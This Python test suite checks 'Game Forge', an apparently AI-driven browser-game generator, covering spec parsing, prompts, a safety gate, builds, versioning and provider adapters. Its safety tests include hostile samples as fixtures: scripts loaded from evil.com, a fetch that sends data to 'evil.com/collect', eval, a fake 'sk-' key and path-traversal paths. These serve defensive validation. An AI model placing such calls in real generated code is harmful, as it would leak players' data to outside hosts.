#!/usr/bin/env python3
"""Game Forge test suite — spec, safety, build, projects, pipeline, adapters.

Run: python3 tests/test-forge.py
No network, no API key, no user data: everything happens in a temp
AURA_DATA_DIR plus a stubbed provider.
"""

import json
import os
import shutil
import sys
import tempfile
import threading
import time
import zipfile

_TMP = tempfile.mkdtemp(prefix="forge-test-")
os.environ["AURA_DATA_DIR"] = _TMP
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

P = F = 0


def ok(name, cond, detail=""):
    global P, F
    if cond:
        P += 1
        print("  \x1b[32m✓\x1b[0m %s" % name)
    else:
        F += 1
        print("  \x1b[31m✗\x1b[0m %s %s" % (name, ("— " + str(detail))[:220] if detail else ""))


def sec(title):
    print("\n\x1b[36m%s\x1b[0m" % title)


from server.games.forge import build, files, pipeline, projects, prompts, spec  # noqa: E402
from server.games.forge.providers import arena as arena_mod  # noqa: E402
from server.games.forge.providers.base import result  # noqa: E402

GOOD = {
    "index.html": """<!DOCTYPE html><html><head><title>Ping</title>
<link rel="stylesheet" href="assets/style.css"></head>
<body><canvas id="c" width="300" height="200"></canvas>
<h1>Ping</h1><script src="assets/game.js"></script></body></html>""",
    "assets/style.css": "body{margin:0;background:#111}canvas{display:block}",
    "assets/game.js": """(function(){var c=document.getElementById('c').getContext('2d');
var t=0;document.addEventListener('keydown',function(){t++;});
function loop(){c.fillStyle='#123';c.fillRect(0,0,300,200);
if(t>3){c.fillStyle='#fff';c.fillText('YOU WIN',120,100);}
requestAnimationFrame(loop);}loop();})();""",
    "README.md": "# Ping\n\nRun a static server and open index.html. WASD moves. Reach score 4 to win.\n",
}

# ── 1. spec ──────────────────────────────────────────────────────────────
sec("Phase 1 — idea interpretation")
s = spec.from_idea("Create a first-person puzzle game where resetting time creates "
                   "a ghost that repeats my previous actions, no combat, no inventory")
ok("title is a short phrase", 0 < len(s["title"]) <= 60, s["title"])
ok("genre read as puzzle", "puzzle" in s["genre"], s["genre"])
ok("perspective read as first-person", s["perspective"] == "first-person", s["perspective"])
ok("echo mechanic becomes core action", "replay" in s["core_action"], s["core_action"])
ok("first-person controls present",
   any("WASD" in c for c in s["controls"]) and any("mouse" in c for c in s["controls"]),
   s["controls"])
ok("no duplicated controls", len(s["controls"]) == len(set(s["controls"])), s["controls"])
ok("controls include reset + interact",
   any("R to reset" in c for c in s["controls"]) and any("E to interact" in c for c in s["controls"]))
ok("'no combat' honoured", any("combat" in p for p in s["prohibited"]), s["prohibited"])
ok("prototype scope by default", s["scope_class"] == "Prototype", s["scope_class"])

snake = spec.from_idea("a snake game where the apples move")
ok("snake read as arcade", snake["genre"] in ("arcade", "snake", "arcade"), snake["genre"])
ok("top-down default kept", snake["perspective"] == "top-down", snake["perspective"])

sec("Phase 2 — feasibility and scope")
cls, note = spec.classify_scope("make me an open world multiplayer unreal engine game")
ok("excessive ask classified as prototype slice", cls == "Prototype", cls)
ok("slice gets an explanation", "Sliced" in note, note)
cls2, _ = spec.classify_scope("a small snake clone")
ok("small ask stays prototype", cls2 == "Prototype", cls2)
ok("medium hint detected",
   spec.classify_scope("[a game with three levels and a boss]")[1] != "")
norm = spec.normalise({"title": "X" * 200, "controls": "WASD; E", "junk": 1})
ok("normalise clamps title", len(norm["title"]) <= 1200 and "junk" not in norm)
ok("normalise splits control string", norm["controls"] == ["WASD", "E"], norm["controls"])
ok("normalise fills hook fallback", bool(norm["hook"]))
ok("completeness never spams questions",
   len(spec.completeness({"title": "x"})["essential"]) <= 1)
bp = spec.blueprint_markdown(s)
ok("blueprint has a table and scope", "| Genre |" in bp and "Prototype" in bp, bp[:120])

# ── 2. prompts ───────────────────────────────────────────────────────────
sec("Phase 3 — prompt construction")
bp_prompt = prompts.build_prompt(s)
ok("prompt carries the spec", "CORE LOOP" in bp_prompt and "WIN:" in bp_prompt)
ok("prompt lists every control",
   all(c in bp_prompt for c in s["controls"]), s["controls"][:3])
ok("prompt lists prohibitions", all(p in bp_prompt for p in s["prohibited"]))
ok("prompt demands deliverables", "index.html" in bp_prompt and "README.md" in bp_prompt)
ok("prompt forbids placeholders", "placeholder" in prompts.SYSTEM.lower())
ok("prompt is deterministic", prompts.build_prompt(s) == bp_prompt)
mod = prompts.modify_prompt(s, GOOD, "make the player faster")
ok("modify prompt names the change", "make the player faster" in mod)
ok("modify prompt lists current files", "assets/game.js" in mod)
rep = prompts.repair_prompt(s, [("index.html", GOOD["index.html"])],
                            ["assets/game.js: SyntaxError: Unexpected token"])
ok("repair prompt carries the error", "Unexpected token" in rep)
ok("repair prompt carries the source", "<canvas" in rep)

# ── 3. extraction + safety ───────────────────────────────────────────────
sec("Phase 4/5 — extraction and safety gate")
text = ("# Ping\n\n```index.html\n" + GOOD["index.html"] + "\n```\n"
        "```assets/style.css\n" + GOOD["assets/style.css"] + "\n```\n"
        "```assets/game.js\n" + GOOD["assets/game.js"] + "\n```\n"
        "```README.md\n" + GOOD["README.md"] + "\n```")
parsed = files.parse_files(text)
ok("four files parsed", sorted(parsed) == ["README.md", "assets/game.js",
                                           "assets/style.css", "index.html"], sorted(parsed))
ok("bare html fence becomes index.html",
   "index.html" in files.parse_files("```html\n<!DOCTYPE html><html></html>\n```"))
ok("bare js fence becomes assets/game.js",
   "assets/game.js" in files.parse_files("```js\nvar a = 1;\n```"))
ok("unlabelled html document recovered",
   "index.html" in files.parse_files("<!DOCTYPE html><html><script>x()</script></html>"))
ok("duplicate keeps the larger body",
   len(files.parse_files("```index.html\nhi\n```\n```index.html\n" + GOOD["index.html"] + "\n```")["index.html"]) > 10)
ok("empty text → no files", files.parse_files("") == {})

clean = files.inspect(GOOD)
ok("clean project passes", clean["ok"], clean["errors"])
ok("clean project has no errors", clean["errors"] == [], clean["errors"])
ok("index.html required", "No index.html" in " ".join(
    files.inspect({"assets/game.js": "var a=1;"})["errors"]))


def blocked(name, tree, needle=""):
    rep = files.inspect(tree)
    hit = any(needle in e for e in rep["errors"]) if needle else not rep["ok"]
    ok(name, hit, rep["errors"][:2])


blocked("absolute path rejected", {"C:/Windows/evil.html": "<html></html>",
                                   "index.html": GOOD["index.html"]}, "absolute")
blocked("path traversal rejected",
        {"../escape.js": "x", "index.html": GOOD["index.html"]}, "traversal")
blocked("unknown extension rejected",
        {"index.html": GOOD["index.html"], "run.exe": "MZ"}, "not allowed")
blocked("external script blocked",
        {"index.html": '<html><script src="https://cdn.evil.com/x.js"></script></html>'},
        "external asset")
blocked("fetch to a remote host blocked",
        {"index.html": GOOD["index.html"],
         "assets/game.js": "fetch('https://evil.com/collect?d=1');"}, "network")
blocked("eval blocked",
        {"index.html": GOOD["index.html"], "assets/game.js": "eval('1+1');"}, "dynamic-code")
blocked("service worker blocked",
        {"index.html": GOOD["index.html"],
         "assets/game.js": "navigator.serviceWorker.register('sw.js');"}, "service worker")
blocked("credential-shaped string blocked",
        {"index.html": GOOD["index.html"],
         "assets/game.js": "var k='sk-abcdefghijklmnopqrstuvwx';"}, "credential-shaped")
ok("README talking about localhost is fine", files.inspect({
    "index.html": GOOD["index.html"], "assets/style.css": GOOD["assets/style.css"],
    "assets/game.js": GOOD["assets/game.js"],
    "README.md": "Open http://localhost:8080/ to play."})["ok"])
warn = files.inspect({"index.html": GOOD["index.html"],
                      "assets/game.js": "alert('hi');"})
ok("alert is a warning, not an error", warn["ok"] and any("alert" in w for w in warn["warnings"]),
   warn["warnings"])
pkg = files.inspect(dict(GOOD, **{"package.json": json.dumps(
    {"name": "x", "dependencies": {"three": "0.160.0"}})}))
ok("package.json deps need approval", pkg["approvals"] and pkg["approvals"][0]["kind"] == "dependencies",
   pkg["approvals"])
badjs = files.inspect({"index.html": GOOD["index.html"],
                       "assets/game.js": "function broken( {"})
ok("javascript syntax error caught", not badjs["ok"], badjs["errors"])
big = files.inspect({"index.html": GOOD["index.html"],
                     "assets/game.js": "var a=1;\n" * 30000})
ok("oversize file rejected", not big["ok"], big["errors"])

# ── 4. build + test ──────────────────────────────────────────────────────
sec("Phase 6 — build, launch, smoke")
res = build.build_and_test(GOOD)
ok("good project reaches tested", res["status"] == "tested", res["status"])
ok("launch fetched the entry point over HTTP",
   res["report"]["launch"]["ok"] and res["report"]["launch"]["requests"][0]["status"] == 200,
   res["report"]["launch"])
ok("launch also fetched the css and js",
   len(res["report"]["launch"]["requests"]) >= 3,
   [r["path"] for r in res["report"]["launch"]["requests"]])
ok("smoke checks all pass", res["report"]["smoke"]["ok"], res["report"]["smoke"])
ok("status labels are the directive's vocabulary",
   build.STATUS_LABEL["tested"] == "Tested successfully"
   and build.STATUS_LABEL["running_with_warnings"] == "Running with warnings")
warn_tree = dict(GOOD)
warn_tree.pop("README.md")
wres = build.build_and_test(warn_tree)
ok("missing README → running with warnings",
   wres["status"] == "running_with_warnings", wres["status"])
fail = build.build_and_test({"index.html": "<html><script src='https://evil.com/x.js'></script></html>"})
ok("unsafe project → build failed", fail["status"] == "build_failed", fail["status"])
ok("failed project was never launched", fail["report"]["launch"].get("skipped") is True)
ok("repair errors are extracted", any("evil.com" in e for e in build.repair_errors(fail)),
   build.repair_errors(fail)[:2])

# ── 5. projects / versions / export ──────────────────────────────────────
sec("Projects, versions, export")
meta = projects.create(spec.from_idea("ping"), title="Ping")
pid = meta["id"]
ok("project id is safe", projects.valid_id(pid), pid)
ok("invalid id refused", not projects.valid_id("../../etc"), "guard")
v1 = projects.save_version(pid, GOOD, label="first build", status="tested")
ok("version 1 saved", v1["n"] == 1 and projects.load_meta(pid)["currentVersion"] == 1)
ok("files land on disk", sorted(projects.list_files(pid)) == sorted(GOOD), projects.list_files(pid))
ok("file read works", projects.read_file(pid, "assets/game.js").startswith("(function"))
ok("traversal read refused", projects.read_file(pid, "../meta.json") is None)
ok("asset bytes readable", projects.read_asset(pid, "index.html").startswith(b"<!DOCTYPE"))
ok("traversal asset refused", projects.read_asset(pid, "../meta.json") is None)
v2 = projects.save_version(pid, dict(GOOD, **{"README.md": "# Ping v2\n"}), label="tweak")
ok("version 2 saved", v2["n"] == 2)
cp = projects.checkpoint(pid, "manual")
ok("checkpoint adds a version", cp["ok"] and cp["version"]["n"] == 3)
rest = projects.restore(pid, 1)
ok("restore makes a new version from v1",
   rest["ok"] and rest["version"] == 4 and "v2" not in projects.read_file(pid, "README.md"),
   projects.read_file(pid, "README.md"))
z = projects.export_zip(pid)
ok("zip export works", z["ok"] and z["bytes"] > 100, z.get("message"))
with zipfile.ZipFile(z["path"]) as zf:
    names = zf.namelist()
ok("zip holds the sources", "index.html" in names and "assets/game.js" in names, names)
ok("zip never holds meta.json", "meta.json" not in names, names)
ok("zip carries the spec", "NOVA-FORGE-SPEC.json" in names, names)
ok("export marks the project exported", projects.load_meta(pid)["status"] == "exported")
ok("delete removes it", projects.delete(pid)["ok"] and projects.load_meta(pid) is None)

# ── 6. providers ─────────────────────────────────────────────────────────
sec("Provider adapters")
real_load = arena_mod.load_key
arena_mod.load_key = lambda: ("", "")
a = arena_mod.ArenaProvider()
av = a.check_availability()
ok("arena without a key reports needs_key", av["available"] is False and av["needs_key"] is True)
ok("arena caps name the documented model", "coding-router-preview" in a.get_capabilities()["models"])
res_ = a.generate_project(s, "prompt")
ok("arena generate without key fails cleanly", res_["ok"] is False and "key" in res_["error"])
ok("arena never leaks a key in errors", "Bearer" not in (res_["error"] or ""))
ok("arena base url is the documented one", arena_mod.BASE_URL == "https://api.arena.ai/v1")

parsed_completion = arena_mod.ArenaProvider._extract({
    "model": "coding-router-preview",
    "choices": [{"message": {"content": "hello"}}],
    "usage": {"total_tokens": 12}})
ok("completion parsing pulls text + usage",
   parsed_completion[0] == "hello" and parsed_completion[2]["total_tokens"] == 12)
ok("content-parts completion parsed",
   arena_mod.ArenaProvider._extract({"choices": [{"message": {"content": [
       {"type": "text", "text": "a"}, {"type": "text", "text": "b"}]}}]})[0] == "ab")


class _FakeHTTPError(Exception):
    code = 401

    def read(self):
        return b'{"error":{"message":"bad key"}}'


msg, retry = arena_mod._http_error(_FakeHTTPError())
ok("401 message explains the key problem", "rejected" in msg and retry is False, msg)
ok("401 message mentions the free-router restriction", "Claude Code" in msg, msg)


class _Fake429(_FakeHTTPError):
    code = 429


msg2, retry2 = arena_mod._http_error(_Fake429())
ok("429 is retryable", retry2 is True and "rate limited" in msg2.lower(), msg2)
arena_mod.load_key = real_load

fake_ollama = type("P", (), {
    "id": "ollama", "label": "Local Ollama",
    "check_availability": lambda self: {"available": False, "reason": "not running"},
    "get_capabilities": lambda self: {"models": []},
    "estimate_usage": lambda self, s: {"prompt_tokens_est": 1},
})


class FakeProvider:
    id = "fake"
    label = "Fake"

    def __init__(self, outputs):
        self.outputs = list(outputs)
        self.calls = 0

    def check_availability(self):
        return {"available": True, "reason": "stub"}

    def get_capabilities(self):
        return {"models": ["stub"]}

    def estimate_usage(self, s):
        return {"prompt_tokens_est": 10}

    def _next(self):
        out = self.outputs[min(self.calls, len(self.outputs) - 1)]
        self.calls += 1
        return out

    def generate_project(self, spec_, prompt, cancel=None):
        return self._next()

    def modify_project(self, spec_, files_, change, prompt, cancel=None):
        return self._next()

    def repair_project(self, spec_, files_, errors, prompt, cancel=None):
        return self._next()


def as_text(tree):
    return "# Built\n\n" + "\n\n".join("```%s\n%s\n```" % (k, v) for k, v in sorted(tree.items()))


# ── 7. pipeline (stubbed provider) ───────────────────────────────────────
sec("Pipeline — generate, repair, version, modify")
fake = FakeProvider([result(True, text=as_text({"index.html": GOOD["index.html"],
                                               "assets/game.js": "function broken( {"})),
                     result(True, text=as_text(GOOD))])
orig_chain = pipeline.provider_chain
pipeline.provider_chain = lambda pid, model: [fake]
job = pipeline.start_create("a ping game where you press keys to win")
for _ in range(120):
    j = pipeline.get_job(job["id"])
    if j["status"] != "running":
        break
    time.sleep(0.25)
ok("create job finishes", j["status"] == "done", (j["status"], j["error"]))
ok("repair ran after the bad first build", fake.calls >= 2, fake.calls)
pid2 = j["projectId"]
_status2 = projects.load_meta(pid2)["status"]
ok("repaired project is tested", _status2 == "tested", _status2)
ok("project has a version with files", projects.list_files(pid2).get("assets/game.js") is not None)
ok("job steps explain the pipeline",
   any(s["stage"] == "repairing" for s in j["steps"])
   and any(s["stage"] == "done" for s in j["steps"]),
   [s["stage"] for s in j["steps"]])

job2 = pipeline.start_modify(pid2, "make the player faster")
for _ in range(120):
    j2 = pipeline.get_job(job2["id"])
    if j2["status"] != "running":
        break
    time.sleep(0.25)
meta2 = projects.load_meta(pid2)
ok("modify finishes", j2["status"] == "done", (j2["status"], j2["error"]))
ok("modify checkpointed before changing", len(meta2["versions"]) >= 3,
   [v["label"] for v in meta2["versions"]])
ok("modify produced a new current version", meta2["currentVersion"] == len(meta2["versions"]))
ok("modify kept every original file",
   all(f in projects.list_files(pid2) for f in GOOD), projects.list_files(pid2))
undo = pipeline.restore(pid2)
ok("undo restores the pre-change build", undo["ok"] and undo["restoredFrom"] >= 1, undo)

# repair cap: a provider that never fixes anything must stop
always_bad = FakeProvider([result(True, text=as_text({"index.html": "<html><script src='https://evil.com/x.js'></script></html>"}))])
pipeline.provider_chain = lambda pid, model: [always_bad]
job3 = pipeline.start_create("unsafe build")
for _ in range(140):
    j3 = pipeline.get_job(job3["id"])
    if j3["status"] != "running":
        break
    time.sleep(0.25)
ok("unfixable build ends as a failure", j3["status"] == "error", j3["status"])
ok("repair attempts are capped", always_bad.calls <= pipeline.MAX_REPAIRS + 1, always_bad.calls)
ok("failed job says why", bool(j3["error"]))

no_provider = FakeProvider([])
pipeline.provider_chain = lambda pid, model: []
job4 = pipeline.start_create("no provider")
for _ in range(40):
    j4 = pipeline.get_job(job4["id"])
    if j4["status"] != "running":
        break
    time.sleep(0.1)
ok("no provider → clear error, no fake success",
   j4["status"] == "error" and "provider" in j4["error"].lower(), j4["error"])

# ── 8. demo (ECHO) end to end ────────────────────────────────────────────
pipeline.provider_chain = orig_chain
sec("ECHO demonstration project (bundled, offline)")
demo_job = pipeline.start_demo()
for _ in range(160):
    dj = pipeline.get_job(demo_job["id"])
    if dj["status"] != "running":
        break
    time.sleep(0.25)
ok("ECHO builds through the real pipeline", dj["status"] == "done", dj.get("error"))
echo_pid = dj["projectId"]
_echo_status = projects.load_meta(echo_pid)["status"]
ok("ECHO is tested, not merely generated", _echo_status == "tested", _echo_status)
echo_files = projects.list_files(echo_pid)
ok("ECHO ships index/css/js/README", sorted(echo_files) ==
   ["README.md", "assets/game.js", "assets/style.css", "index.html"], sorted(echo_files))
js = echo_files["assets/game.js"]
for label, pattern in (("movement", "keys[\"w\"]"), ("mouse look", "movementX"),
                       ("jump", "player.jump"), ("interact", "function inspect"),
                       ("reset", "function resetRoom"), ("echoes", "echoAt"),
                       ("plates", "PLATES"), ("door", "door.open"),
                       ("win state", "function win")):
    ok("ECHO implements %s" % label, pattern in js, pattern)
ok("ECHO has no combat", not any(w in js.lower() for w in ("shoot", "gun", "enemy")))

# Level design: the exit must be unreachable until the door opens, and both
# plates must be reachable on foot (an echo can hold the other).
import re as _re  # noqa: E402
_map = _re.search(r"var MAP = \[(.*?)\];", js, _re.S).group(1)
_rows = _re.findall(r'"([^"]*)"', _map)
_at = lambda x, z: _rows[int(z)][int(x)] if 0 <= int(z) < len(_rows) and 0 <= int(x) < len(_rows[0]) else "#"


def _reach(block_door):
    start = (5, 12)
    seen, queue = {start}, [start]
    while queue:
        x, z = queue.pop(0)
        for nx, nz in ((x + 1, z), (x - 1, z), (x, z + 1), (x, z - 1)):
            cell = _at(nx, nz)
            if (nx, nz) in seen or cell == "#" or (block_door and cell == "D"):
                continue
            seen.add((nx, nz))
            queue.append((nx, nz))
    return seen


_closed, _open = _reach(True), _reach(False)
ok("ECHO exit is sealed while the door is shut", (7, 6) not in _closed)
ok("ECHO exit is reachable once the door opens", (7, 6) in _open)
ok("ECHO both plates are reachable on foot",
   all((int(x) + 0, int(z) + 0) in _closed for x, z in
       [(3, 2), (10, 10)]), [(3, 2) in _closed, (10, 10) in _closed])
ok("ECHO door sits between two walkable cells", (8, 9) in _open and (8, 7) in _open)
report = projects.load_meta(echo_pid)["versions"][0]["report"]
ok("ECHO launch test passed", report["launch"]["ok"], report["launch"].get("error"))
ok("ECHO smoke passed", report["smoke"]["ok"], report["smoke"].get("failed"))
echo_zip = projects.export_zip(echo_pid)
ok("ECHO exports", echo_zip["ok"] and echo_zip["bytes"] > 1000, echo_zip.get("bytes"))

# ── 9. api surface ───────────────────────────────────────────────────────
sec("Action surface")
from server.games.forge import dispatch  # noqa: E402

ok("forge_capabilities answers", dispatch("forge_capabilities", {}).get("ok"))
caps = dispatch("forge_capabilities", {})
ok("capabilities list providers", {p["id"] for p in caps["providers"]} == {"arena", "ollama", "demo"})
ok("statuses use the directive vocabulary",
   "Tested successfully" in [s["label"] for s in caps["statuses"]])
def _has_secret_field(obj):
    if isinstance(obj, dict):
        return any(k.lower() in ("key", "apikey", "api_key", "token", "secret")
                   or _has_secret_field(v) for k, v in obj.items())
    if isinstance(obj, list):
        return any(_has_secret_field(v) for v in obj)
    return False


ok("no secret field is ever returned", not _has_secret_field(caps["providers"]))
ok("no bearer-shaped string in capabilities",
   "bearer " not in json.dumps(caps).lower())
ok("forge_spec returns a blueprint", dispatch("forge_spec", {"idea": "a pong game"})["blueprint"].startswith("##"))
ok("forge_spec rejects empty", dispatch("forge_spec", {"idea": " "})["ok"] is False)
ok("forge_create rejects empty", dispatch("forge_create", {"idea": ""})["ok"] is False)
ok("forge_get rejects bad id", dispatch("forge_get", {"id": "../x"})["ok"] is False)
ok("forge_file rejects bad id", dispatch("forge_file", {"id": "zz", "path": "index.html"})["ok"] is False)
ok("forge_validate reports a tree", dispatch("forge_validate", {"files": GOOD})["report"]["ok"])
ok("unknown action refused", dispatch("forge_nope", {})["ok"] is False)

shutil.rmtree(_TMP, ignore_errors=True)
print("\n\x1b[36mPASS %d\x1b[0m \x1b[31mFAIL %d\x1b[0m" % (P, F))
sys.exit(1 if F else 0)
